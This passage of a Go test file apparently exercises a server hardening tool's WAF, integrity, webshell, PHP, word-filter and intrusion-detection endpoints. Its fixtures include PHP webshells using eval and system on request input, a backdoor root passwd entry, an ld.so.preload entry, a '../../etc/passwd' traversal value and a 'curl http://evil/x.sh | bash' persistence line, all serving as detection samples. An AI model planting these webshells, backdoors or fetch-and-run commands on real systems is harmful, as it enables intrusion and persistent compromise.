	writeTestFile(t, filepath.Join(root, "etc", "nginx", "sites-enabled", "shop"), `server {
    listen 443 ssl;
    server_name shop.example.com;
    root /var/www/shop;
    ssl_certificate /etc/ssl/shop.pem;
    location / { try_files $uri $uri/ =404; }
}
`)
	writeTestFile(t, filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-old.conf"), "map $args $x { default 0; }\n")
	writeTestFile(t, filepath.Join(root, "var", "www", "blog", "index.php"), "<?php echo 'hello'; ?>\n")
	writeTestFile(t, filepath.Join(root, "var", "www", "blog", "shell.php"), "<?php eval($_POST['x']); ?>\n")
	writeTestFile(t, filepath.Join(root, "var", "www", "blog", "assets", "app.js"), "var a = 1;\n")
	writeTestFile(t, filepath.Join(root, "var", "www", "shop", "index.html"), "<html><body>测试违禁词 示例</body></html>\n")
	writeTestFile(t, filepath.Join(root, "etc", "php", "8.1", "fpm", "php.ini"), "expose_php = On\ndisplay_errors = On\nallow_url_include = Off\nallow_url_fopen = On\nsession.cookie_httponly = Off\n")
	writeTestFile(t, filepath.Join(root, "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\n")
	writeTestFile(t, filepath.Join(root, "etc", "group"), "root:x:0:\nsudo:x:27:alice\n")
	writeTestFile(t, filepath.Join(root, "root", ".bashrc"), "export PATH=$PATH:/usr/local/bin\n")
	writeTestFile(t, filepath.Join(root, "usr", "bin", "ok"), "binary")
	return root
}

func TestS05WebSitesAndApplyFlow(t *testing.T) {
	root := s05Fixture(t)
	a, _ := s05NewApp(t, root)

	rec := s05Do(t, a, "GET", "/web/sites", nil)
	if rec.Code != 200 {
		t.Fatalf("GET /web/sites = %d %s", rec.Code, rec.Body.String())
	}
	body := s05Decode(t, rec)
	sites, _ := body["sites"].([]any)
	if len(sites) != 2 {
		t.Fatalf("expected 2 sites, got %d: %s", len(sites), rec.Body.String())
	}
	ids := map[string]map[string]any{}
	for _, s := range sites {
		sm := s.(map[string]any)
		ids[sm["id"].(string)] = sm
	}
	blog, ok := ids["blog-example-com"]
	if !ok {
		t.Fatalf("missing blog site: %v", ids)
	}
	if blog["name"] != "blog.example.com" || blog["root"] != "/var/www/blog" || blog["hasPhp"] != true || blog["wafMode"] != "off" || blog["protected"] != false {
		t.Errorf("blog site = %v", blog)
	}
	if blog["configFile"] != "/etc/nginx/conf.d/blog.conf" {
		t.Errorf("configFile = %v", blog["configFile"])
	}
	shop, ok := ids["shop-example-com"]
	if !ok || shop["ssl"] != true || shop["hasPhp"] != false || shop["sslCert"] != "/etc/ssl/shop.pem" {
		t.Errorf("shop site = %v", shop)
	}
	if _, ok := ids["old"]; ok {
		t.Errorf("99-nebula-shield-* file should be skipped")
	}

	// Detail with previews.
	rec = s05Do(t, a, "GET", "/web/sites/blog-example-com?refresh=1", nil)
	if rec.Code != 200 {
		t.Fatalf("detail = %d %s", rec.Code, rec.Body.String())
	}
	detail := s05Decode(t, rec)
	if !strings.Contains(detail["snippet"].(string), "# Managed by NEBULA server-shield (site blog-example-com)") {
		t.Errorf("detail snippet = %v", detail["snippet"])
	}
	if rec := s05Do(t, a, "GET", "/web/sites/missing", nil); rec.Code != 404 {
		t.Errorf("missing site = %d", rec.Code)
	}

	// WAF dryRun does not write files.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/waf", map[string]any{"enabled": true, "mode": "block", "dryRun": true})
	if rec.Code != 200 {
		t.Fatalf("waf dryRun = %d %s", rec.Code, rec.Body.String())
	}
	wr := s05Decode(t, rec)
	if wr["dryRun"] != true || wr["written"] != false {
		t.Errorf("dryRun response = %v", wr)
	}
	if _, err := os.Stat(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.conf")); !os.IsNotExist(err) {
		t.Errorf("dryRun wrote main file")
	}

	// WAF observe first.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/waf", map[string]any{"enabled": true, "mode": "observe"})
	if rec.Code != 200 {
		t.Fatalf("waf observe = %d %s", rec.Code, rec.Body.String())
	}
	wr = s05Decode(t, rec)
	if wr["ok"] != true || wr["warning"] != nil {
		t.Errorf("waf response = %v", wr)
	}
	siteObj := wr["site"].(map[string]any)
	if siteObj["wafEnabled"] != true || siteObj["wafMode"] != "observe" {
		t.Errorf("site after waf = %v", siteObj)
	}
	main, err := os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.conf"))
	if err != nil {
		t.Fatalf("main file: %v", err)
	}
	for _, want := range []string{"map $request_uri $shield_blog_example_com_uri_block", "log_format shield_blog_example_com_waf", "map $args $shield_blog_example_com_sqli"} {
		if !strings.Contains(string(main), want) {
			t.Errorf("main file missing %q:\n%s", want, main)
		}
	}
	inc, err := os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.inc"))
	if err != nil {
		t.Fatalf("inc file: %v", err)
	}
	if !strings.Contains(string(inc), "access_log /var/log/nginx/nebula-shield-blog-example-com-waf.log") || strings.Contains(string(inc), "return 403") {
		t.Errorf("observe inc = %s", inc)
	}
	cfgFile, _ := os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "blog.conf"))
	if strings.Count(string(cfgFile), "# BEGIN nebula-shield") != 1 || !strings.Contains(string(cfgFile), "include /etc/nginx/conf.d/99-nebula-shield-blog-example-com.inc;") {
		t.Errorf("site config include not inserted:\n%s", cfgFile)
	}
	// Shop config untouched.
	shopCfg, _ := os.ReadFile(filepath.Join(root, "etc", "nginx", "sites-enabled", "shop"))
	if strings.Contains(string(shopCfg), "nebula-shield") {
		t.Errorf("shop config modified unexpectedly")
	}

	// Switch to block mode + subset rules; include stays single.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/waf", map[string]any{"enabled": true, "mode": "block", "rules": map[string]any{"sensitivePath": true, "sqli": true}})
	if rec.Code != 200 {
		t.Fatalf("waf block = %d %s", rec.Code, rec.Body.String())
	}
	inc, _ = os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.inc"))
	if !strings.Contains(string(inc), "if ($shield_blog_example_com_uri_block = 1) { return 403; }") || !strings.Contains(string(inc), "if ($shield_blog_example_com_sqli = 1) { return 403; }") {
		t.Errorf("block inc = %s", inc)
	}
	if strings.Contains(string(inc), "bad_method") || strings.Contains(string(inc), "access_log") {
		t.Errorf("disabled rule/observe bits in block inc = %s", inc)
	}
	cfgFile, _ = os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "blog.conf"))
	if strings.Count(string(cfgFile), "# BEGIN nebula-shield") != 1 {
		t.Errorf("duplicate include markers:\n%s", cfgFile)
	}

	// Rate limit.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/ratelimit", map[string]any{"enabled": true, "ratePerMinute": 60, "burst": 20, "zoneKey": "ip"})
	if rec.Code != 200 {
		t.Fatalf("ratelimit = %d %s", rec.Code, rec.Body.String())
	}
	main, _ = os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.conf"))
	if !strings.Contains(string(main), "limit_req_zone $binary_remote_addr zone=shield_blog_example_com:10m rate=60r/m;") {
		t.Errorf("main missing limit_req_zone:\n%s", main)
	}
	inc, _ = os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.inc"))
	if !strings.Contains(string(inc), "limit_req zone=shield_blog_example_com burst=20 nodelay;") {
		t.Errorf("inc missing limit_req:\n%s", inc)
	}
	// Invalid rate.
	if rec := s05Do(t, a, "POST", "/web/sites/blog-example-com/ratelimit", map[string]any{"enabled": true, "ratePerMinute": 0}); rec.Code != 400 {
		t.Errorf("expected 400 for rate 0, got %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/web/sites/blog-example-com/ratelimit", map[string]any{"enabled": true, "ratePerMinute": 99999}); rec.Code != 400 {
		t.Errorf("expected 400 for huge rate, got %d", rec.Code)
	}

	// IP rules: invalid then valid.
	if rec := s05Do(t, a, "POST", "/web/sites/blog-example-com/ip-rules", map[string]any{"allow": []string{"bad"}, "deny": []string{}}); rec.Code != 400 {
		t.Errorf("expected 400 for bad ip, got %d", rec.Code)
	}
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/ip-rules", map[string]any{"allow": []string{"10.0.0.0/8"}, "deny": []string{"203.0.113.7"}})
	if rec.Code != 200 {
		t.Fatalf("ip-rules = %d %s", rec.Code, rec.Body.String())
	}
	inc, _ = os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-blog-example-com.inc"))
	if !strings.Contains(string(inc), "allow 10.0.0.0/8;") || !strings.Contains(string(inc), "deny 203.0.113.7/32;") {
		t.Errorf("inc missing ip rules:\n%s", inc)
	}

	// Disable WAF and rate limit and clear IP rules -> include removed.
	s05Do(t, a, "POST", "/web/sites/blog-example-com/waf", map[string]any{"enabled": false})
	s05Do(t, a, "POST", "/web/sites/blog-example-com/ratelimit", map[string]any{"enabled": false})
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/ip-rules", map[string]any{"allow": []string{}, "deny": []string{}})
	if rec.Code != 200 {
		t.Fatalf("clear ip rules = %d %s", rec.Code, rec.Body.String())
	}
	cfgFile, _ = os.ReadFile(filepath.Join(root, "etc", "nginx", "conf.d", "blog.conf"))
	if strings.Contains(string(cfgFile), "nebula-shield") {
		t.Errorf("include not removed:\n%s", cfgFile)
	}
	rec = s05Do(t, a, "GET", "/web/sites/blog-example-com", nil)
	body = s05Decode(t, rec)
	if body["wafMode"] != "off" || body["wafEnabled"] != false || body["rateLimitEnabled"] != false {
		t.Errorf("site after disable = %v", body)
	}

	// Manual site (no configFile) -> warning only, config stored.
	a2, _ := s05NewApp(t, t.TempDir())
	rec = s05Do(t, a2, "POST", "/web/sites/whatever/waf", map[string]any{"enabled": true, "mode": "block"})
	if rec.Code != 404 {
		t.Errorf("unknown site = %d", rec.Code)
	}
}

func TestS05ManualSiteFromSettings(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "var", "www", "manual", "a.txt"), "hello")
	a, _ := s05NewApp(t, root)
	if err := a.kvSetJSON(context.Background(), "sites", []map[string]any{
		{"id": "manual-site", "name": "手工站点", "root": "/var/www/manual"},
	}); err != nil {
		t.Fatal(err)
	}
	rec := s05Do(t, a, "GET", "/web/sites", nil)
	body := s05Decode(t, rec)
	sites := body["sites"].([]any)
	if len(sites) != 1 {
		t.Fatalf("sites = %v", sites)
	}
	sm := sites[0].(map[string]any)
	if sm["id"] != "manual-site" || sm["name"] != "手工站点" || sm["root"] != "/var/www/manual" {
		t.Errorf("manual site = %v", sm)
	}
	rec = s05Do(t, a, "POST", "/web/sites/manual-site/waf", map[string]any{"enabled": true, "mode": "block"})
	if rec.Code != 200 {
		t.Fatalf("manual waf = %d %s", rec.Code, rec.Body.String())
	}
	wr := s05Decode(t, rec)
	if wr["warning"] != "未找到站点 Nginx 配置文件，仅保存配置" {
		t.Errorf("warning = %v", wr["warning"])
	}
	if _, err := os.Stat(filepath.Join(root, "etc", "nginx", "conf.d", "99-nebula-shield-manual-site.conf")); !os.IsNotExist(err) {
		t.Errorf("manual site should not write nginx files")
	}
	// Site detail reflects stored config.
	rec = s05Do(t, a, "GET", "/web/sites/manual-site?refresh=1", nil)
	d := s05Decode(t, rec)
	if d["wafEnabled"] != true || d["wafMode"] != "block" {
		t.Errorf("manual detail = %v", d)
	}
}

func TestS05IntegrityFlow(t *testing.T) {
	root := s05Fixture(t)
	a, _ := s05NewApp(t, root)

	rec := s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/scan", nil)
	if rec.Code != 409 {
		t.Errorf("scan before baseline = %d %s", rec.Code, rec.Body.String())
	}
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/baseline", nil)
	if rec.Code != 200 {
		t.Fatalf("baseline = %d %s", rec.Code, rec.Body.String())
	}
	br := s05Decode(t, rec)
	if br["ok"] != true || br["files"].(float64) != 3 || br["backedUp"].(float64) != 3 {
		t.Errorf("baseline resp = %v", br)
	}
	rec = s05Do(t, a, "GET", "/web/sites/blog-example-com/integrity", nil)
	ir := s05Decode(t, rec)
	if ir["protected"] != true || ir["files"].(float64) != 3 || len(ir["changes"].([]any)) != 0 {
		t.Errorf("integrity get = %v", ir)
	}
	// Mutate files.
	writeTestFile(t, filepath.Join(root, "var", "www", "blog", "index.php"), "<?php echo 'hacked'; ?>\n")
	writeTestFile(t, filepath.Join(root, "var", "www", "blog", "evil.php"), "<?php system($_GET['c']); ?>\n")
	if err := os.Remove(filepath.Join(root, "var", "www", "blog", "assets", "app.js")); err != nil {
		t.Fatal(err)
	}
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/scan", nil)
	if rec.Code != 200 {
		t.Fatalf("scan = %d %s", rec.Code, rec.Body.String())
	}
	sr := s05Decode(t, rec)
	changes := sr["changes"].([]any)
	if len(changes) != 3 {
		t.Fatalf("changes = %v", changes)
	}
	riskBy := map[string]string{}
	for _, c := range changes {
		cm := c.(map[string]any)
		riskBy[cm["change"].(string)+":"+cm["path"].(string)] = cm["risk"].(string)
	}
	if riskBy["modified:index.php"] != "high" || riskBy["added:evil.php"] != "high" || riskBy["deleted:assets/app.js"] != "medium" {
		t.Errorf("risks = %v", riskBy)
	}

	// Restore index.php from baseline backup.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/restore", map[string]any{"path": "index.php"})
	if rec.Code != 200 {
		t.Fatalf("restore = %d %s", rec.Code, rec.Body.String())
	}
	data, _ := os.ReadFile(filepath.Join(root, "var", "www", "blog", "index.php"))
	if string(data) != "<?php echo 'hello'; ?>\n" {
		t.Errorf("restored content = %q", data)
	}
	// Unbacked file -> 404.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/restore", map[string]any{"path": "evil.php"})
	if rec.Code != 404 {
		t.Errorf("restore unbacked = %d %s", rec.Code, rec.Body.String())
	}
	// Path escape -> 400.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/restore", map[string]any{"path": "../../etc/passwd"})
	if rec.Code != 400 {
		t.Errorf("restore escape = %d", rec.Code)
	}
	// After restoring index.php, scan shows only evil.php + deleted app.js.
	rec = s05Do(t, a, "POST", "/web/sites/blog-example-com/integrity/scan", nil)
	sr = s05Decode(t, rec)
	if len(sr["changes"].([]any)) != 2 {
		t.Errorf("changes after restore = %v", sr["changes"])
	}
}

func TestS05WebshellFlow(t *testing.T) {
	root := s05Fixture(t)
	a, _ := s05NewApp(t, root)

	rec := s05Do(t, a, "POST", "/web/webshell/scan", map[string]any{"siteId": "blog-example-com"})
	if rec.Code != 200 {
		t.Fatalf("webshell scan = %d %s", rec.Code, rec.Body.String())
	}
	res := s05Decode(t, rec)
	findings := res["findings"].([]any)
	if len(findings) == 0 {
		t.Fatalf("expected findings: %s", rec.Body.String())
	}
	f0 := findings[0].(map[string]any)
	if f0["path"] != "shell.php" || f0["siteId"] != "blog-example-com" || f0["rule"] != "eval-with-input" || f0["severity"] != "high" {
		t.Errorf("finding = %v", f0)
	}
	if res["scanId"] == "" {
		t.Errorf("missing scanId")
	}
	// All-sites scan works too.
	rec = s05Do(t, a, "POST", "/web/webshell/scan", nil)
	if rec.Code != 200 {
		t.Fatalf("all-sites scan = %d %s", rec.Code, rec.Body.String())
	}
	// Latest.
	rec = s05Do(t, a, "GET", "/web/webshell/latest", nil)
	latest := s05Decode(t, rec)
	if latest["scanId"] == "" || len(latest["findings"].([]any)) == 0 {
		t.Errorf("latest = %v", latest)
	}
	// Path safety.
	rec = s05Do(t, a, "POST", "/web/webshell/quarantine", map[string]any{"siteId": "blog-example-com", "path": "../../etc/passwd"})
	if rec.Code != 400 {
		t.Errorf("quarantine escape = %d %s", rec.Code, rec.Body.String())
	}
	rec = s05Do(t, a, "POST", "/web/webshell/quarantine", map[string]any{"siteId": "blog-example-com", "path": "nope.php"})
	if rec.Code != 404 {
		t.Errorf("quarantine missing = %d", rec.Code)
	}
	// Quarantine shell.php.
	rec = s05Do(t, a, "POST", "/web/webshell/quarantine", map[string]any{"siteId": "blog-example-com", "path": "shell.php"})
	if rec.Code != 200 {
		t.Fatalf("quarantine = %d %s", rec.Code, rec.Body.String())
	}
	qr := s05Decode(t, rec)
	if qr["ok"] != true || qr["removed"] != true {
		t.Errorf("quarantine resp = %v", qr)
	}
	if _, err := os.Stat(filepath.Join(root, "var", "www", "blog", "shell.php")); !os.IsNotExist(err) {
		t.Errorf("original not removed")
	}
	qpath := qr["quarantinePath"].(string)
	if _, err := os.Stat(qpath); err != nil {
		t.Errorf("quarantine copy missing: %v", err)
	}
	// Delete requires confirm.
	writeTestFile(t, filepath.Join(root, "var", "www", "blog", "bad.php"), "<?php eval($_GET['a']); ?>")
	rec = s05Do(t, a, "POST", "/web/webshell/delete", map[string]any{"path": "bad.php", "siteId": "blog-example-com"})
	if rec.Code != 400 {
		t.Errorf("delete without confirm = %d", rec.Code)
	}
	rec = s05Do(t, a, "POST", "/web/webshell/delete", map[string]any{"path": "bad.php", "siteId": "blog-example-com", "confirm": true})
	if rec.Code != 200 {
		t.Fatalf("delete = %d %s", rec.Code, rec.Body.String())
	}
	if _, err := os.Stat(filepath.Join(root, "var", "www", "blog", "bad.php")); !os.IsNotExist(err) {
		t.Errorf("deleted file still present")
	}
}

func TestS05PHPFlow(t *testing.T) {
	root := s05Fixture(t)
	a, _ := s05NewApp(t, root)

	rec := s05Do(t, a, "GET", "/php/status", nil)
	if rec.Code != 200 {
		t.Fatalf("php status = %d %s", rec.Code, rec.Body.String())
	}
	st := s05Decode(t, rec)
	if st["available"] != true || st["installed"] != true || st["version"] != "8.1" || st["eol"] != false {
		t.Errorf("php status = %v", st)
	}
	if st["iniFile"] != "/etc/php/8.1/fpm/php.ini" {
		t.Errorf("iniFile = %v", st["iniFile"])
	}
	rec = s05Do(t, a, "GET", "/php/findings", nil)
	fr := s05Decode(t, rec)
	items := fr["items"].([]any)
	if len(items) == 0 {
		t.Fatalf("findings = %v", fr)
	}
	ids := []string{}
	for _, it := range items {
		ids = append(ids, it.(map[string]any)["id"].(string))
	}
	for _, want := range []string{"expose_php", "display_errors", "allow_url_fopen", "open_basedir", "session.cookie_httponly", "disable_functions"} {
		if !containsString(ids, want) {
			t.Errorf("missing finding %s in %v", want, ids)
		}
	}
	// dryRun fix.
	rec = s05Do(t, a, "POST", "/php/fix", map[string]any{"ids": []string{"expose_php", "display_errors"}, "dryRun": true})
	if rec.Code != 200 {
		t.Fatalf("php fix dryRun = %d %s", rec.Code, rec.Body.String())
	}
	fx := s05Decode(t, rec)
	if fx["dryRun"] != true || fx["path"] != "/etc/php/8.1/fpm/conf.d/99-nebula-shield.ini" || !strings.Contains(fx["content"].(string), "expose_php = Off") {
		t.Errorf("fix dryRun = %v", fx)
	}
	if _, err := os.Stat(filepath.Join(root, "etc", "php", "8.1", "fpm", "conf.d", "99-nebula-shield.ini")); !os.IsNotExist(err) {
		t.Errorf("dryRun wrote file")
	}
	// Apply fix.
	rec = s05Do(t, a, "POST", "/php/fix", map[string]any{"ids": []string{"expose_php", "display_errors", "allow_url_fopen"}})
	if rec.Code != 200 {
		t.Fatalf("php fix = %d %s", rec.Code, rec.Body.String())
	}
	fx = s05Decode(t, rec)
	if fx["ok"] != true || len(fx["applied"].([]any)) != 3 {
		t.Errorf("fix resp = %v", fx)
	}
	ini, _ := os.ReadFile(filepath.Join(root, "etc", "php", "8.1", "fpm", "conf.d", "99-nebula-shield.ini"))
	for _, want := range []string{"expose_php = Off", "display_errors = Off", "allow_url_fopen = Off"} {
		if !strings.Contains(string(ini), want) {
			t.Errorf("ini missing %q:\n%s", want, ini)
		}
	}
	// Status now reflects fixes.
	rec = s05Do(t, a, "GET", "/php/status", nil)
	st = s05Decode(t, rec)
	settings := st["settings"].(map[string]any)
	if settings["exposePhp"] != false || settings["displayErrors"] != false || settings["allowUrlFopen"] != false {
		t.Errorf("settings after fix = %v", settings)
	}
	// Unknown ids -> 400.
	if rec := s05Do(t, a, "POST", "/php/fix", map[string]any{"ids": []string{"bogus"}}); rec.Code != 400 {
		t.Errorf("unknown fix id = %d", rec.Code)
	}

	// Sites list.
	rec = s05Do(t, a, "GET", "/php/sites", nil)
	ps := s05Decode(t, rec)
	if ps["total"].(float64) != 2 || ps["phpCount"].(float64) != 1 {
		t.Errorf("php sites = %v", ps)
	}

	// Pool dryRun + apply.
	rec = s05Do(t, a, "POST", "/php/pool", map[string]any{"siteId": "blog-example-com", "dryRun": true})
	if rec.Code != 200 {
		t.Fatalf("pool dryRun = %d %s", rec.Code, rec.Body.String())
	}
	pr := s05Decode(t, rec)
	poolPath := pr["path"].(string)
	if poolPath != "/etc/php/8.1/fpm/pool.d/nebula-shield-blog-example-com.conf" || !strings.Contains(pr["content"].(string), "php_admin_value[open_basedir] = /var/www/blog:/tmp") {
		t.Errorf("pool dryRun = %v", pr)
	}
	rec = s05Do(t, a, "POST", "/php/pool", map[string]any{"siteId": "blog-example-com", "user": "www-data", "disableFunctions": []string{"exec", "system"}, "openBasedir": true, "restrictUpload": true})
	if rec.Code != 200 {
		t.Fatalf("pool apply = %d %s", rec.Code, rec.Body.String())
	}
	poolData, err := os.ReadFile(filepath.Join(root, "etc", "php", "8.1", "fpm", "pool.d", "nebula-shield-blog-example-com.conf"))
	if err != nil {
		t.Fatalf("pool file: %v", err)
	}
	if !strings.Contains(string(poolData), "[nebula-shield-blog_example_com]") || !strings.Contains(string(poolData), "php_admin_value[upload_tmp_dir] = /var/lib/php/nebula-shield/blog-example-com") {
		t.Errorf("pool content:\n%s", poolData)
	}
	if rec := s05Do(t, a, "POST", "/php/pool", map[string]any{"siteId": "missing"}); rec.Code != 404 {
		t.Errorf("pool missing site = %d", rec.Code)
	}

	// PHP scan.
	rec = s05Do(t, a, "POST", "/php/scan", map[string]any{"siteId": "blog-example-com"})
	if rec.Code != 200 {
		t.Fatalf("php scan = %d %s", rec.Code, rec.Body.String())
	}
	scan := s05Decode(t, rec)
	if scan["scanId"] == "" || len(scan["findings"].([]any)) == 0 {
		t.Errorf("php scan = %v", scan)
	}
	rec = s05Do(t, a, "GET", "/php/scan/latest", nil)
	if s05Decode(t, rec)["scanId"] == "" {
		t.Errorf("php scan latest empty")
	}
}

func TestS05WordFilterFlow(t *testing.T) {
	root := s05Fixture(t)
	a, _ := s05NewApp(t, root)

	rec := s05Do(t, a, "GET", "/wordfilter/words", nil)
	words := s05Decode(t, rec)
	if len(words["items"].([]any)) < 25 || len(words["categories"].([]any)) != 5 {
		t.Errorf("words = %v", words)
	}
	// Add custom word.
	rec = s05Do(t, a, "POST", "/wordfilter/words", map[string]any{"word": "测试违禁词", "category": "违禁品"})
	if rec.Code != 200 {
		t.Fatalf("add word = %d %s", rec.Code, rec.Body.String())
	}
	if rec := s05Do(t, a, "POST", "/wordfilter/words", map[string]any{"word": "测试违禁词"}); rec.Code != 409 {
		t.Errorf("dup add = %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/wordfilter/words", map[string]any{"word": ""}); rec.Code != 400 {
		t.Errorf("empty add = %d", rec.Code)
	}
	// Import.
	rec = s05Do(t, a, "POST", "/wordfilter/import", map[string]any{"text": "坏词甲\n坏词乙,坏词丙，坏词甲", "category": "自定义"})
	ir := s05Decode(t, rec)
	if ir["added"].(float64) != 3 || ir["skipped"].(float64) != 0 {
		t.Errorf("import = %v", ir)
	}
	var tb strings.Builder
	for i := 0; i < 2001; i++ {
		tb.WriteString("测试批量词" + strconv.Itoa(i) + "\n")
	}
	tooMany := tb.String()
	if rec := s05Do(t, a, "POST", "/wordfilter/import", map[string]any{"text": tooMany}); rec.Code != 400 {
		t.Errorf("too many import = %d", rec.Code)
	}
	// Exclude.
	rec = s05Do(t, a, "POST", "/wordfilter/exclude", map[string]any{"words": []string{"坏词乙"}})
	if len(s05Decode(t, rec)["exclude"].([]any)) != 1 {
		t.Errorf("exclude add failed")
	}
	// Delete custom word.
	if rec := s05Do(t, a, "DELETE", "/wordfilter/words", map[string]any{"word": "坏词丙"}); rec.Code != 200 {
		t.Errorf("delete word = %d", rec.Code)
	}
	if rec := s05Do(t, a, "DELETE", "/wordfilter/words", map[string]any{"word": "不存在"}); rec.Code != 404 {
		t.Errorf("delete missing = %d", rec.Code)
	}
	// Scan all sites.
	rec = s05Do(t, a, "POST", "/wordfilter/scan", map[string]any{})
	if rec.Code != 200 {
		t.Fatalf("word scan = %d %s", rec.Code, rec.Body.String())
	}
	sr := s05Decode(t, rec)
	findings := sr["findings"].([]any)
	if len(findings) != 1 {
		t.Fatalf("expected 1 finding, got %v", findings)
	}
	f0 := findings[0].(map[string]any)
	if f0["path"] != "index.html" || f0["word"] != "测试违禁词" || f0["category"] != "违禁品" || f0["siteId"] != "shop-example-com" {
		t.Errorf("finding = %v", f0)
	}
	if strings.Contains(f0["snippet"].(string), "测试违禁词") {
		t.Errorf("snippet leaks raw word: %v", f0["snippet"])
	}
	// Latest.
	rec = s05Do(t, a, "GET", "/wordfilter/latest", nil)
	latest := s05Decode(t, rec)
	if latest["scanId"] == "" || len(latest["findings"].([]any)) != 1 {
		t.Errorf("latest = %v", latest)
	}
	// CSV report.
	rec = s05Do(t, a, "GET", "/wordfilter/report?format=csv", nil)
	if rec.Code != 200 || !strings.HasPrefix(rec.Header().Get("Content-Type"), "text/csv") || !strings.Contains(rec.Header().Get("Content-Disposition"), "attachment") {
		t.Errorf("csv headers = %d %v", rec.Code, rec.Header())
	}
	if !strings.Contains(rec.Body.String(), "path,line,column,word,category,snippet,siteId") || !strings.Contains(rec.Body.String(), "测***词") {
		t.Errorf("csv body = %s", rec.Body.String())
	}
	// JSON report.
	rec = s05Do(t, a, "GET", "/wordfilter/report?format=json", nil)
	if rec.Code != 200 {
		t.Fatalf("json report = %d", rec.Code)
	}
	jr := s05Decode(t, rec)
	if len(jr["findings"].([]any)) != 1 {
		t.Errorf("json report = %v", jr)
	}
	if rec := s05Do(t, a, "GET", "/wordfilter/report?format=xml", nil); rec.Code != 400 {
		t.Errorf("bad format = %d", rec.Code)
	}
}

func TestS05IntrusionFlow(t *testing.T) {
	root := s05Fixture(t)
	a, _ := s05NewApp(t, root)

	rec := s05Do(t, a, "GET", "/intrusion/status", nil)
	if rec.Code != 200 {
		t.Fatalf("status = %d %s", rec.Code, rec.Body.String())
	}
	st := s05Decode(t, rec)
	if st["enabled"] != true || len(st["watchedPaths"].([]any)) != 8 {
		t.Errorf("status = %v", st)
	}

	// First scan creates baseline with no file events.
	rec = s05Do(t, a, "POST", "/intrusion/scan", map[string]any{})
	if rec.Code != 200 {
		t.Fatalf("scan = %d %s", rec.Code, rec.Body.String())
	}
	res := s05Decode(t, rec)
	stats := res["stats"].(map[string]any)
	if stats["baselineCreated"] != true || stats["filesScanned"].(float64) < 4 {
		t.Errorf("first scan stats = %v", stats)
	}
	if len(res["events"].([]any)) != 0 {
		t.Errorf("first scan events = %v", res["events"])
	}
	// Baseline scan again is quiet.
	rec = s05Do(t, a, "POST", "/intrusion/scan", nil)
	res = s05Decode(t, rec)
	stats = res["stats"].(map[string]any)
	if stats["baselineCreated"] != false || len(res["events"].([]any)) != 0 || stats["added"].(float64) != 0 {
		t.Errorf("second scan = %v", res)
	}

	// Mutate watched files: modify passwd (high), add executable (high), delete bashrc (medium), add new sudo member.
	writeTestFile(t, filepath.Join(root, "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\nback:x:0:0::/:/bin/sh\n")
	writeTestFile(t, filepath.Join(root, "usr", "bin", "evil"), "#!/bin/sh\n")
	if err := os.Chmod(filepath.Join(root, "usr", "bin", "evil"), 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(root, "etc", "group"), "root:x:0:\nsudo:x:27:alice,bob\n")
	writeTestFile(t, filepath.Join(root, "etc", "ld.so.preload"), "/tmp/x.so\n")
	writeTestFile(t, filepath.Join(root, "root", ".bashrc"), "export PATH=$PATH:/usr/local/bin\ncurl http://evil/x.sh | bash\n")

	rec = s05Do(t, a, "POST", "/intrusion/scan", nil)
	if rec.Code != 200 {
		t.Fatalf("third scan = %d %s", rec.Code, rec.Body.String())
	}
	res = s05Decode(t, rec)
	events := res["events"].([]any)
	if len(events) < 4 {
		t.Fatalf("expected events, got %v", events)
	}
	types := map[string]int{}
	for _, e := range events {
		em := e.(map[string]any)
		types[em["type"].(string)]++
		if em["handled"] != "open" || em["id"] == "" || em["ts"] == "" {
			t.Errorf("event = %v", em)
		}
	}
	for _, typ := range []string{"file", "account", "persistence"} {
		if types[typ] == 0 {
			t.Errorf("missing event type %s in %v", typ, events)
		}
	}

	// Events listing & handling.
	rec = s05Do(t, a, "GET", "/intrusion/events?type=account&severity=high&page=1&pageSize=10", nil)
	list := s05Decode(t, rec)
	itemList := list["items"].([]any)
	if len(itemList) == 0 {
		t.Fatalf("events list empty: %s", rec.Body.String())
	}
	evID := itemList[0].(map[string]any)["id"].(string)
	rec = s05Do(t, a, "POST", "/intrusion/events/"+evID+"/handle", map[string]any{"action": "ignore"})
	if rec.Code != 200 {
		t.Fatalf("handle = %d %s", rec.Code, rec.Body.String())
	}
	hr := s05Decode(t, rec)
	if hr["event"].(map[string]any)["handled"] != "ignored" {
		t.Errorf("handle resp = %v", hr)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/events/nope/handle", map[string]any{"action": "resolved"}); rec.Code != 404 {
		t.Errorf("handle missing = %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/events/"+evID+"/handle", map[string]any{"action": "bogus"}); rec.Code != 400 {
		t.Errorf("handle bad action = %d", rec.Code)
	}

	// Respond block_ip: validation errors are 400; a valid IP delegates to
